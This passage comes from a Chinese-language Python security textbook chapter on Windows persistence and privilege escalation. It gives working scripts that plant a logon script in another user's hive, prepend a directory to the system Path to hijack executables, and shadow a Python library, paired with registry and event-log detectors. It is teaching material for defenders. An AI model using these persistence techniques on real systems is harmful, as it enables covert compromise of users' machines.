此程序旨在允许修改`HKCU`和`HKLM`配置单元中的注册表值。运行代码所需的权限取决于所选的配置单元。

`HKCU`存储当前用户账户的配置信息，因此不需要特殊权限。另一方面，将`reghive`设置为`HKLM`运行代码需要管理员级别的权限，因为它会影响系统的所有用户。

将`reghive`和`regpath`的值设置为所需键后，使用适当的权限运行代码。如果成功，代码不会显示任何输出。但是，在注册表编辑器中检查目标键应显示更改，如图4.5所示。

![图4.5：已编辑的自动运行键](img/9ee6ebb7ef7c03336437471946d072b1_94_0.png)

之前，此注册表键仅显示`Default`值和四个命名值。现在，显示了一个名为`SecurityScan`的值，其值指向从代码生成的可执行文件`benign.exe`。此可执行文件现在应在系统启动时自动运行。

## 防御者的注册表监控

上一节讨论了向Windows注册表中的自动运行键添加值以实现跨重启或用户注销的持久化。在本节中，我们研究使用Python来检测注册表中的这些自动运行键。

## DetectRegistryAutorun.py

```python
import winreg

def checkRegAutorun(hive,path):
    autoruns = []
    try:
        key = winreg.OpenKey(hive,path)
        numValues = winreg.QueryInfoKey(key)[1]
    except:
        return []
    for i in range(numValues):
        try:
            [name,data,_] = winreg.EnumValue(key,i)
        except:
            continue
        if len(name)> 0:
            autoruns.append([name,data])
    return autoruns

def printResults(hive,path,autoruns):
    print("Autoruns detected in %s\%s" % (hive,path))
    for autorun in autoruns:
        print("\t%s: %s" % (autorun[0],autorun[1]))
    print()

hives = {
    "HKCU": winreg.HKEY_CURRENT_USER,
    "HKLM": winreg.HKEY_LOCAL_MACHINE}
paths = ["SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"]
def checkAutoruns():
    for hive in hives:
        for path in paths:
            autoruns = checkRegAutorun(hives[hive],path)
            if autoruns:
                printResults(hive,path,autoruns)

    # Check HKU hive
    numKeys = winreg.QueryInfoKey(winreg.HKEY_USERS)[0]
    for i in range(numKeys):
        subKey = winreg.EnumKey(winreg.HKEY_USERS,i)
        for path in paths:
            subpath = "%s\%s" % (subKey,path)
            autoruns = checkRegAutorun(winreg.HKEY_USERS,subpath)
            if autoruns:
                printResults("HKU",subpath,autoruns)

checkAutoruns()
```
代码示例 `DetectRegistryAutorun.py` 读取并打印 Windows 注册表中每个自启动位置的值。这使得检查任何可疑（或不希望出现）的、被设置为在启动或登录时自动运行的项目成为可能。

## 查询 Windows 注册表键

在上一节中，我们查看了 `HKCU` 和 `HKLM` 蜂巢中两个不同位置的自启动键。`checkAutoruns` 函数的第一部分旨在访问这些位置的值。

对于每个键，我们使用 `winreg` 的蜂巢常量和自启动键的相对路径调用 `checkRegAutorun`。然后，调用 `OpenKey` 提供所需键的句柄。请注意，这次我们请求的是对键的只读访问权限。

使用 `winreg`，可以通过索引访问注册表键的值，但我们需要知道要检查的索引范围。这可以通过调用 `QueryInfoKey` 来实现，该函数将先前生成的键作为参数。

调用 `QueryInfoKey` 返回一个包含三个值的数组：

-   该键拥有的子键数量
-   该键拥有的值数量
-   该键最后修改的时间（自 1601 年 1 月 1 日以来的百纳秒数）

此结果中的第二个值告诉我们需要在该键内迭代的值的数量。对于每个值，调用 `EnumValue` 并传入由 `OpenKey` 调用生成的键和索引，会产生一组结果。

这组结果中的前两个值是值的名称和与之关联的数据。如果名称不为空（排除 `Default` 键），则该值及其数据将被添加到 `autorun` 值数组中，供 `printResults` 函数稍后打印。

## 搜索 HKU 蜂巢

`HKLM` 和 `HKCU` 蜂巢只是自启动键可能被添加到系统的三个位置中的两个。计算机还会在 `HKEY_USERS` (`HKU`) 蜂巢中为每个已登录的帐户和组缓存注册表键。

`HKU` 蜂巢的结构与其他蜂巢不同，其顶级键位于 `HKEY` 下，并使用 SID 命名。搜索 `HKU` 蜂巢中修改过的自启动键需要遍历这些键。

同样，调用 `QueryInfoKey`（传入 `HKU` 蜂巢常量）会产生三个输出值。此结果中的第一个值告诉我们 `HKU` 蜂巢中存在的子键数量。然后，我们可以通过遍历此范围并使用 `winreg` 的 `HKU` 常量和当前索引调用 `EnumKey` 来获取每个键的名称。

现在，我们有了帐户的 SID，可以将其与自启动键的相对路径组合，创建从顶级 `HKU` 键开始的完整路径。将其传递给 `checkRegAutoruns` 会生成一个自启动键列表，然后我们可以将其打印出来。

## 运行代码

以管理员身份运行此代码（`python DetectRegistryAutorun.py`）应产生与以下类似的结果（为提高可读性稍作编辑）：

```
>python DetectRegistryAutorun.py
Autoruns detected in
HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
        Adobe Reader Synchronizer:
                "C:\Program Files (x86)\Adobe\Acrobat Reader DC\Reader\AdobeCollabSync.exe"

Autoruns detected in
HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
        SecurityHealth:
                %windir%\system32\SecurityHealthSystray.exe
        RtkAudUService:
                "C:\WINDOWS\System32\DriverStore\FileRepository\realtekservice.inf_amd64_bc81681eb27bc1ae\RtkAudUService64.exe" - background
        WavesSvc:
                "C:\WINDOWS\System32\DriverStore\FileRepository\wavesapo8de.inf_amd64_f9e3e5f664173b9e\WavesSvc64.exe" -Jack
        XMouseButtonControl:
                C:\Program Files\Highresolution Enterprises\X-Mouse Button Control\XMouseButtonControl.exe /notportable /delay
        SecurityScan:
                C:\Users\hepos\Documents\Freelance\Wiley\Python for Cyber security\Chapter 5\Code\Temp\benign.exe

Autoruns detected in
HKU\S-1-5-21-524849353-310586374-791561826-1001\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
        Adobe Reader Synchronizer:
                "C:\Program Files (x86)\Adobe\Acrobat Reader DC\Reader\AdobeCollabSync.exe"
```

我们可以看到 `SecurityScan` 自启动值被插入到上一节提到的 `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 自启动位置中。此外，请注意 `HKCU` 和 `HKU` 位置之间的重复，因为当前用户帐户的结果会同时出现在两者中。

## 劫持执行流

修改 Windows 注册表中的自启动键是实现持久化的几种选项之一。另一个选项是劫持合法进程的执行流。

许多不同的程序由操作系统自动运行或由用户定期运行，这些应用程序通常导入外部库来完成某些任务。通过用恶意应用程序或库替换合法应用程序或库，可以确保恶意代码定期执行。

## 修改 Windows 路径

大多数时候，在运行程序时——尤其是在终端中——你不会指定要执行的文件的确切位置。相反，你说明要运行的应用程序的名称（例如 `python.exe`），并依赖操作系统来确定应该执行哪个文件。

在底层，大多数操作系统使用 `Path` 环境变量来执行此操作。`Path` 是一个目录列表，操作系统会搜索该列表以找到具有正确名称的文件。由于此搜索是先到先得，因此出现在 `Path` 中较早列出的目录中的文件具有更高的优先级，并且会优先于 `Path` 中较晚列出的目录中的文件执行。

## ChangePath.py

```python
import os, winreg

def readPathValue(reghive,regpath):
    reg = winreg.ConnectRegistry(None,reghive)
    key = winreg.OpenKey(reg,regpath,access=winreg.KEY_READ)
    index = 0
    while True:
        val = winreg.EnumValue(key,index)
        if val[0] == "Path":
            return val[1]
        index += 1

def editPathValue(reghive,regpath,targetdir):
    path = readPathValue(reghive,regpath)
    if targetdir in path:
        return
    newpath = targetdir + ";" + path
    reg = winreg.ConnectRegistry(None,reghive)
    key = winreg.OpenKey(reg,regpath,access=winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key,"Path",0,winreg.REG_EXPAND_SZ,newpath)

# Modify user path
#reghive = winreg.HKEY_CURRENT_USER
#regpath = "Environment"
targetdir = os.getcwd()
#editPathValue(reghive,regpath,targetdir)

# Modify SYSTEM path
reghive = winreg.HKEY_LOCAL_MACHINE
regpath = "SYSTEM\CurrentControlSet\Control\Session Manager\Environment"
editPathValue(reghive,regpath,targetdir)
```
代码示例 `ChangePath.py` 旨在修改 `Path` 以允许恶意软件实现持久化。通过将位置添加到 `Path` 并将与合法且常用可执行文件同名的恶意软件放置在这些位置，任何对这些可执行文件的请求都会导致其恶意同名文件运行。

## 访问 Windows 路径

Windows 的 `Path` 可以从几个不同的位置访问，而从哪里读取或修改它会影响其持久性。在 Windows 命令提示符下，`Path` 是一个 `Environment`（环境）变量，可以通过以下方式访问：

```
>echo %Path%
C:\Program Files (x86)\Common Files\Oracle\Java\javapath;C:\WINDOWS\system32;C:\WINDOWS;C:\WINDOWS\System32\Wbem;C:\WINDOWS\System32\WindowsPowerShell\v1.0\;C:\WINDOWS\System32\OpenSSH\;C:\Program Files\PuTTY\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Local\Microsoft\WindowsApps
```

如上所示，Windows 可执行文件（`System32` 文件夹等）以及其他应用程序的目录都出现在 Windows `Path` 中。

`Path` 可以在命令提示符下修改，但这个环境变量只是临时的。任何对 `Path` 的持久性修改都需要直接或间接地修改 Windows 注册表。

前面显示的 `Path` 是通过连接两个注册表键的值派生而来的：

- HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment
- HKCU\Environment

每个键都包含一个名为 `Path` 的值，完整的 `Path` 由 `HKLM` 的值后跟 `HKCU` 的值组成。这意味着 Windows 有一个适用于所有用户的 `Path`（主要是与 `System32` 相关的文件夹），以及每个用户各自的 `Path`。

修改注册表中这两个 `Path` 值中的任何一个都会改变用户的 `Path`，并且各有优缺点。修改 `HKLM` 中的值影响范围更广，更有效（因为这些值在搜索顺序中出现得更早），但需要管理员权限。另一方面，`HKCU` 的值可以使用用户级权限修改，但影响较小。

## 修改 Path

要将目录添加到 `Path`，我们需要执行三个步骤：

1.  读取 Windows 注册表中当前 `Path` 值的值。
2.  在 `Path` 中的所需位置添加目录。
3.  将修改后的 `Path` 值写回注册表。

`editPathValue` 函数详细说明了这个过程，但第一步由 `readPathValue` 完成，它需要目标配置单元的名称（`HKLM` 或 `HKCU`）以及到 `Path` 值的相对路径。

Python 的 `winreg` 库不允许按名称访问注册表值，因此我们需要搜索 `Path` 值。与上一节一样，我们可以通过使用 `QueryInfoKey` 和 `EnumValue` 的组合来遍历值列表来完成此操作。`EnumValue` 返回的第一个值是值的名称，因此如果该名称与 "Path" 匹配，`readPathValue` 函数就返回该值的内容。

了解了当前的 `Path` 后，我们就可以构建新的 `Path` 值。为了最大化修改后 `Path` 的影响，我们将目标目录放在开头，这样它在搜索顺序中会更早出现。

有了新的路径，我们就可以更新 Windows 注册表中的 `Path` 值。为此，我们需要使用 `OpenKey` 打开注册表键，同时请求 `KEY_SET_VALUE` 权限，这与之前调用该函数时只需要读取权限或需要创建全新键的能力不同。

有了这个句柄，我们可以通过使用以下参数调用 `SetValueEx` 来设置 `Path` 的新值：

-   **key**：这是使用 `OpenKey` 生成的键的句柄。
-   **value_name**：这是要设置的值的名称（`Path`）。
-   **reserved:** 这始终为 0。
-   **type:** 这是要设置的值的数据类型。这将是 `REG_EXPAND_SZ`，表示它是一个包含需要扩展的环境变量引用的字符串（例如 `%WINDIR%`）。
-   **value:** 这是要设置的值（我们的新 `Path`）。

## 运行代码

如前所述，运行此代码所需的权限取决于要修改的注册表配置单元。更改 `HKLM` 中的路径需要管理员访问权限，而修改 `HKCU` 中的用户路径只需要用户级权限。

在 Windows 命令提示符下，打印 `Path`，运行 `ChangePath`，然后再次打印 `Path`，如下所示：

```
>echo %Path%
C:\Program Files (x86)\Common Files\Oracle\Java\javapath;C:\WINDOWS\system32;C:\WINDOWS;C:\WINDOWS\System32\Wbem;C:\WINDOWS\System32\WindowsPowerShell\v1.0\;C:\WINDOWS\System32\OpenSSH\;C:\Program Files\PuTTY\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Local\Microsoft\WindowsApps

>python ChangePath.py

> echo %Path%
C:\Program Files (x86)\Common Files\Oracle\Java\javapath;C:\WINDOWS\system32;C:\WINDOWS;C:\WINDOWS\System32\Wbem;C:\WINDOWS\System32\WindowsPowerShell\v1.0\;C:\WINDOWS\System32\OpenSSH\;C:\Program Files\PuTTY\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\;C:\Users\hepos\AppData\Local\Programs\Python\Python39\;C:\Users\hepos\AppData\Local\Microsoft\WindowsApps
```

注意，没有任何变化。原因是命令提示符使用的是存储在 Windows 注册表中的 `Path` 的本地副本，我们的更改不会传播。但是，新的命令提示符实例将具有新的 `Path`，并且新的 `Path` 会立即显示在注册表编辑器中，如 [图 4.6](#figure-46) 所示。

![](img/9ee6ebb7ef7c03336437471946d072b1_104_0.png)

**[图 4.6](#figure-46)：修改后的路径值**

修改了 `Path` 后，我们为用恶意软件替换合法功能奠定了基础。然而，为了使其产生任何价值，仍然需要将恶意软件放置在指定位置，并将其命名为与合法应用程序相同的名称。

## 防御者的路径管理

Windows `Path` 记录在 Windows 注册表中，这意味着使用 Python 可以轻松访问和修改它。确定 `Path` 是否已被修改以及如何被修改则更为困难。

Windows 注册表中的值的处理方式类似于文件。如果你曾经意外覆盖过一个重要的文件，你就知道文件没有记忆。一旦被覆盖，它们就消失了。这很成问题，因为我们可以猜测 `Path` 是否已被修改，但我们并不总是能知道它是如何被修改的。

### 通过时间戳检测路径修改

与文件一样，Windows 注册表键有一个 `Last Modified`（最后修改）时间戳。如果该时间戳是最近的，它可能指向一个被修改的 `Path`。请注意，这里说的是注册表*键*有时间戳，而不是注册表*值*。Windows `Path` 是 `Environment` 键下的值之一，`Last Modified` 时间戳适用于此键下的所有值。

### DetectPathModificationRegistry.py

```python
import filetime, winreg
from datetime import datetime, timedelta

delta = timedelta(weeks=2)
t = filetime.from_datetime(datetime.now() - delta)

def checkTimeDelta(time):
    if t < time:
        return True
    else:
        return False

def checkPath(hive, hivename, regpath):
    try:
        key = winreg.OpenKey(hive, regpath, access=winreg.KEY_READ)
        result = winreg.QueryInfoKey(key)
        if checkTimeDelta(result[2]):
            print("Path at %s\%s has potentially been modified. Current Path:" % (hivename, regpath))
            val = winreg.QueryValueEx(key, "Path")[0]
            for v in val.split(";"):
                print("\t%s" % v)
    except Exception as e:
        return

def checkPaths():
    # Check SYSTEM Path
    checkPath(winreg.HKEY_LOCAL_MACHINE, "HKLM",
        "SYSTEM\CurrentControlSet\Control\Session Manager\Environment")

    # Check Current User Path
    checkPath(winreg.HKEY_CURRENT_USER, "HKCU", "Environment")

    # Check User Paths
    try:
        numUsers = winreg.QueryInfoKey(winreg.HKEY_USERS)[0]
        for i in range(numUsers):
            userKey = winreg.EnumKey(winreg.HKEY_USERS, i)
            regPath = "%s\%s" % (userKey, "Environment")
            checkPath(winreg.HKEY_USERS, "HKU", regPath)
    except Exception as e:
        return

checkPaths()
```

## 启用审计事件

Windows 为 Windows 注册表中键的修改定义了一个事件代码：`4657`。问题在于，此事件默认是禁用的，这意味着我们需要在键被修改之前，为感兴趣的注册表键激活监控。

审计可以在本地安全策略或组安全策略中启用，如图 4.7 所示。

![图 4.7：本地安全策略对话框](img/9ee6ebb7ef7c03336437471946d072b1_108_0.png)

**图 4.7：** 本地安全策略对话框

在图中，`Audit object access`（审核对象访问）设置为 `No auditing`（无审核）。将其设置为同时审核 `Success`（成功）和 `Failure`（失败）尝试。

启用审计后，需要指定要监控的特定键。在注册表编辑器中，右键单击左侧边栏中的 `Environment` 键，然后单击“权限”。这将打开“权限”对话框，如图 4.8 所示。

![图 4.8：权限对话框](img/9ee6ebb7ef7c03336437471946d072b1_109_0.png)

**图 4.8：** 权限对话框

单击“高级”按钮将打开“高级安全设置”对话框，如图 4.9 所示，我们需要的是“审核”选项卡。

![图 4.9：高级安全设置对话框](img/9ee6ebb7ef7c03336437471946d072b1_110_0.png)

**图 4.9：** 高级安全设置对话框

默认情况下，此处不显示任何内容，但可以通过单击“添加”按钮来添加审计。在图 4.9 中，授予了所有人对此键及其子键的完全控制权限以进行审计。

完成所有这些操作后，我们已为 Windows 注册表中的一个值启用了审计。然而，这足以让我们使用 Windows 事件日志监控对 `Path` 的修改。

## 监控审计日志

通过为 Windows 注册表中的 `Environment` 键启用审计，我们可以获得关于已更改的 `Path` 值的更好信息。图 4.10 显示了在启用审计后运行 `ChangePath.py` 的一个示例事件。

![图 4.10：已编辑的注册表值事件](img/9ee6ebb7ef7c03336437471946d072b1_111_0.png)

**图 4.10：** 已编辑的注册表值事件

在此事件记录中，我们获得了一些有用的信息，包括以下内容：

- 被编辑的键
- 执行编辑的进程的名称和 PID
- 被修改的值（`Path`）
- 旧的 `Path` 值
- 新的 `Path` 值

以下代码示例（名为 `DetectPathModificationEvent.py`）使用 Python 处理此事件记录并提取有用信息。

### DetectPathModificationEvent.py

```python
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server,logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server,filename)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def detectPathModification():
    events = QueryEventLog(4657)
    for event in events:
        if event.StringInserts[5] == "Path":
            key = event.StringInserts[4]
            oldPath = event.StringInserts[9].split(";")
            newPath = event.StringInserts[11].split(";")
            additions = [d for d in newPath if d not in oldPath]
            deletions = [d for d in oldPath if d not in newPath]
            process = event.StringInserts[-1]
            pid = event.StringInserts[-2]
            print("Path at %s modified by %s (PID %s):" % (key,process,pid))
            if additions:
                print("\tAdditions: ")
                for a in additions:
                    print("\t\t%s" % a)
            if deletions:
                print("\tDeletions: ")
                for d in deletions:
                    print("\t\t%s" % d)

detectPathModification()
```

`detectPathModification` 函数使用 `QueryEventLog` 函数从 Windows 事件日志中提取所有事件 ID 为 4657 的实例。然后，它提取 `Path` 的旧值和新值，并按分号将其拆分为目录列表。

使用列表推导式，`additions` 和 `deletions` 变量被填充了添加到 `Path` 或从 `Path` 中移除的值。提取执行修改的进程的名称和 PID 后，将打印事件摘要。

## 运行代码

首先，运行 `ChangePath.py` 程序，在启用审计后更改 `Path`。然后，运行 `DetectPathModificationRegistry.py` 以产生类似于以下内容的结果：

```
>python DetectPathModificationRegistry.py
Path at HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Environment has potentially been modified. Current Path:
    C:\Program Files (x86)\Common Files\Oracle\Java\javapath
    %SystemRoot%\system32
    %SystemRoot%
    %SystemRoot%\System32\Wbem
    %SYSTEMROOT%\System32\WindowsPowerShell\v1.0\n    %SYSTEMROOT%\System32\OpenSSH\n    C:\Program Files\PuTTY\n
Path at HKCU\Environment has potentially been modified. Current Path:
    C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\n    C:\Users\hepos\AppData\Local\Programs\Python\Python39\n    C:\Users\hepos\AppData\Local\Programs\Python\Python38\Scripts\n    C:\Users\hepos\AppData\Local\Programs\Python\Python38\n    C:\Users\hepos\AppData\Local\Microsoft\WindowsApps
    C:\Program Files\ffmpeg\bin
    C:\Program Files (x86)\Nmap

Path at HKU\.DEFAULT\Environment has potentially been modified. Current Path:
    %USERPROFILE%\AppData\Local\Microsoft\WindowsApps

Path at HKU\S-1-5-21-524849353-310586374-791561826-1001\Environment has potentially been modified. Current Path:
    C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5
    C:\Users\hepos\AppData\Local\Programs\Python\Python39\Scripts\n    C:\Users\hepos\AppData\Local\Programs\Python\Python39\n    C:\Users\hepos\AppData\Local\Programs\Python\Python38\Scripts\n    C:\Users\hepos\AppData\Local\Programs\Python\Python38\n    C:\Users\hepos\AppData\Local\Microsoft\WindowsApps
    C:\Program Files\ffmpeg\bin
    C:\Program Files (x86)\Nmap
```

如前所述，由于存在大量误报（并非所有这些 `Path` 都已被修改）且缺乏历史数据，这并不是非常有价值。现在在管理员命令提示符下运行 `DetectPathModificationEvent.py`。

```
>python DetectPathModificationEvent.py
Path at \REGISTRY\USER\S-1-5-21-524849353-310586374-791561826-1001\Environment modified by C:\Users\hepos\AppData\Local\Programs\Python\Python39\python.exe (PID 0x18a4):
Additions:
    C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 5
```

显示的结果更有用。我们不仅知道 `Path` 被修改了，还知道它是如何被修改的以及被哪个进程修改的。虽然修改归因于 `python.exe`，但如果这些修改被证明是恶意的，我们知道要寻找恶意的 Python 脚本。

## 总结

在本章中，我们探讨了实现 MITRE ATT&CK 持久化战术目标的各种方法。我们使用 Python 在 Windows 注册表中创建和检测自启动键，以及更改和检测对 Windows `Path` 的修改。

## 建议练习

1.  修改 `RegAutorun.py` 以在 `HKU` 配置单元内创建自启动键。
2.  重新排序 Windows Path 的值可能与添加或删除目录一样具有破坏性。修改 `DetectPathModificationEvent.py` 以检测此情况。

# 第五章
执行权限提升

上一章探讨了如何利用Python通过持久化机制来巩固攻击者在已入侵计算机上的立足点。本章将讨论如何运用类似技术来获取提升的权限或扩展访问权限。

该主题在MITRE ATT&CK框架的权限提升战术中有所涵盖。图5.1展示了该战术中的13种技术。

![](img/9ee6ebb7ef7c03336437471946d072b1_117_0.png)

在这些技术中，本章将重点关注启动或登录初始化脚本和劫持执行流。第一组示例将研究使用登录脚本来扩展权限，而第二组示例将演示如何劫持Python导入模块的搜索顺序。

本章的代码示例存档可在[https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity)找到，包含以下示例代码文件：

- LogonScript.py
- DetectLogonScript.py
- win32evtlog.py
- PythonLibraryMismatch.py

## 启动或登录初始化脚本

在上一章中，我们讨论了使用启动或登录自动启动执行来实现系统持久化。如果脚本以比创建它的用户更高的权限级别执行，此技术也可用于权限提升。

然而，Windows注册表中的自动运行键并非确保代码在启动或用户登录时运行的唯一方式。Windows和Linux也都支持登录脚本，它们提供几乎相同的功能，但设置方式略有不同。

## 创建恶意登录脚本

与自动运行脚本类似，Windows登录脚本存储在Windows注册表中。然而，这些脚本的位置与自动运行键略有不同。

主要区别之一可以从这些脚本的名称中推测出来。登录脚本仅由用户登录事件触发。这意味着在`HKEY_LOCAL_MACHINE` (`HKLM`)配置单元中没有登录脚本的位置。登录脚本是在各个用户帐户的特定配置单元中为单个用户帐户定义的。

## LogonScript.py

```python
import winreg

# Windows logon script keys
#reghive = winreg.HKEY_CURRENT_USER
#regpath = "Environment"

reghive = winreg.HKEY_USERS
userSID = "<userSID>"
regpath = userSID+"\Environment"

command = "cmd.exe"

# Add registry logon script
key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE)
winreg.SetValueEx(key,"UserInitMprLogonScript",0,winreg.REG_SZ,command)
```

代码示例`LogonScript.py`旨在使用登录脚本来确保代码在用户登录时运行。请注意，该代码可用于将登录脚本添加到`HKCU`配置单元或`HKEY_USERS (HKU)`配置单元内的键中。

## 使用登录脚本实现权限提升

权限提升可能意味着几种不同的情况。可以通过在系统上获得更高级别的权限来提升权限，例如在Windows上从用户级别移动到管理员或`SYSTEM`权限，或者通过获取系统上新帐户的访问权限来扩展访问权限。

Windows登录脚本主要用于第二种情况，因为`HKLM`配置单元中没有登录脚本位置，并且修改`HKU`中其他帐户的键需要管理员级权限。但是，在当前用户或另一个用户帐户的上下文中自动运行代码的能力可以帮助扩展攻击者在已入侵系统上的足迹。

## 创建登录脚本

要创建用户登录脚本，我们需要在Windows注册表中`Environment`键内创建一个名为`UserInitMprLogonScript`的值，该值指向我们希望在登录时执行的命令。这可以通过以下两个命令完成：

```python
key = winreg.OpenKey(reghive, regpath, 0, access=winreg.KEY_WRITE)
winreg.SetValueEx(key, "UserInitMprLogonScript", 0, winreg.REG_SZ, command)
```

给定一个注册表配置单元和用户帐户内`Environment`键的路径，对`OpenKey`的调用会创建一个具有写访问权限的注册表键句柄，允许我们在其中定义新值。对`SetValueEx`的调用使用此句柄定义指向登录脚本的新值。

## 运行代码

与前面的示例一样，运行此代码所需的权限取决于要修改的注册表配置单元。访问用户自己的配置数据（即`HKCU`）仅需要用户级权限，而修改`HKU`配置单元中其他用户的数据则需要管理员访问权限。

此外，在运行脚本修改`HKU`中的值时，请确保目标位置确实可由该帐户访问（即，不在另一个用户帐户的`Documents`文件夹中）。通常，最好将终端命令添加为登录脚本的目标，该命令下载并运行第二阶段恶意软件。

如果您的系统上没有第二个用户帐户，请设置一个并登录到该帐户，以便Windows配置其注册表。然后，要获取该帐户的SID，请运行以下命令：

```
wmic useraccount where name=<USERNAME> get sid
```

在代码中将`userSID`的值设置为此SID，在管理员命令提示符下运行代码，然后登录到新的用户帐户。您应该会看到一个命令提示符窗口打开，但在任务栏中最小化。

## 搜索登录脚本

Windows登录脚本可能构成严重的安全风险，因为它们允许在用户完成登录过程之前在帐户内运行恶意代码。由于这些脚本是在Windows注册表中定义的，我们可以搜索注册表以检测和删除它们。

## DetectLogonScript.py

```python
import winreg

def checkValues(key,keyword):
    numValues = winreg.QueryInfoKey(key)[1]
    for i in range(numValues):
        try:
            values = winreg.EnumValue(key,i)
            if values[0] == keyword:
                return values[1]
        except Exception as e:
            continue
    return None

def checkLogonScripts():
    try:
        numUsers = winreg.QueryInfoKey(winreg.HKEY_USERS)[0]
        for i in range(numUsers):
            userKey = winreg.EnumKey(winreg.HKEY_USERS,i)
            regPath = "%s\%s" % (userKey,"Environment")
            key = winreg.OpenKey(winreg.HKEY_USERS,regPath)
            script = checkValues(key,"UserInitMprLogonScript")
            if script:
                print("Logon script detected at HKU\%s\Environment:\n\t%s" % (userKey,script))
    except:
        return

checkLogonScripts()
```

代码示例`DetectLogonScript.py`使用Python的`winreg`库来执行此操作。此代码类似于上一章演示的`DetectRegistryAutorun.py`脚本，但它查找不同的注册表值。

## 识别自动运行键

在Windows注册表中，登录脚本可以在两个不同的位置定义：

- HKCU/Environment
- HKU/<SID>/Environment

由于`HKCU`的内容与`HKU`中某个帐户的内容相同，`DetectLogonScripts`仅搜索`HKU`配置单元。使用`QueryInfoKey`和`EnumKey`，它遍历此配置单元中与各个帐户SID关联的子键。

对于每个帐户，脚本构建到`Environment`键的路径，并将此路径和目标值的名称传递给`checkValues`。此函数确定是否设置了该值，如果设置了，则返回与该值关联的数据以供打印。

## 运行代码

使用`python DetectLogonScript.py`运行代码（如果检查其他用户的SID，则需要管理员权限）应产生类似于以下输出的内容：

```
>python DetectLogonScript.py
Logon script detected at HKU\S-1-5-21-524849353-310586374-791561826-1004
\Environment:
        cmd.exe
```

如图所示，上一节中生成的登录脚本已被检测到。

## 劫持执行流

在计算机上运行的程序通常以不同的权限运行。理想情况下，这意味着每个应用程序只有其工作所需的权限。然而，很多时候，应用程序被授予的访问权限和权力远远超过其所需。

授予某些应用程序的过多权限对于希望扩展或提升其权限的攻击者来说可能非常宝贵。

权限。如果恶意代码被具有提升权限的进程导入，它通常会以相同的权限运行。

## 注入恶意 Python 库

Python 的一大优点是其强大的库生态系统。通过简单的 `import` 语句，应用程序就能获得各种强大功能。在本书中，Python 模块使我们能够用几行代码实现复杂的攻击或防御。

然而，Python 库也可能成为应用程序的风险来源。如果 Python 脚本意外导入了包含恶意代码的模块，即使脚本从未调用该模块的任何函数，恶意代码也可能被执行。

## Python 如何查找库

在上一章中，我们讨论了 Windows 操作系统如何查找未使用完整路径请求的文件。`Path` 环境变量列出了操作系统将查找具有给定名称文件的位置集合，第一个匹配的文件将被使用。

当 Python 脚本导入库时，Python 采用类似的方法来查找该库。`PYTHONPATH` 描述了 Python 将查找所请求模块的位置列表。

`PYTHONPATH` 的值可能因系统、已安装的 Python 版本以及用户是否修改过而异。它也基于 `PYTHONHOME` 变量的值。

要查看系统的 `PYTHONPATH`，请运行以下命令：

```
>python
>>> import sys
>>> sys.path
['',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\python39.zip',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\DLLs',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages\win32',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages\win32\lib',
'C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages\Pythonwin']
```

如上所示，Python 路径包含多个不同的位置。出于模块导入的目的，路径中的 ZIP 文件将被忽略。

请注意，Python 路径中的第一个位置是一个空字符串。这是因为 Python 总是会在当前目录中查找所需的模块。虽然这使得模块化 Python 脚本变得容易，但也使得劫持 Python 的库 `import` 过程变得容易。

## 创建 Python 库

Python 库只是另一个 Python 脚本。要创建恶意库，请创建一个如下所示的 Python 文件：

### win32evtlog.py

```
print("Not the real win32evtlog")
```

将此文件放置在 Python 库搜索层次结构中比真正的 `win32evtlog` 模块更高的位置，将导致在调用 `import win32evtlog` 时运行此文件。由于本地目录是 Python 搜索的第一个位置，实现这一点并不困难。

## 运行代码

要容易受到此攻击，Python 文件只需导入一个库即可。在创建了如前所述的恶意库之后，运行以下代码行：

```
>python
>>> import win32evtlog
Not the real win32evtlog
```

如上所示，仅仅导入代码就会导致其运行，并且它运行了其“恶意”代码（即打印出警告消息）。虽然这个恶意模块不是很复杂，但它可以用来运行勒索软件、键盘记录器、反向 shell 等。

如果你尝试在前面显示的终端中使用 `win32evtlog` 的任何函数，它们将无法工作，因为恶意版本的库没有实现它们。然而，这个库可以实现为真实库的修改版本，或者导入真实库本身，以使检测这种替换更加困难。

## 检测可疑的 Python 库

正如我们在上一节中看到的，Python 用于搜索要导入的模块的位置列表很长。由于 Python 内置了所有功能，或者可以通过可下载的库访问，因此很难确定是否进行了这种替换。

### PythonLibraryMismatch.py

```
import sys,os

def getImports():
    before = list(sys.modules.keys())
    import test
    after = list(sys.modules.keys())
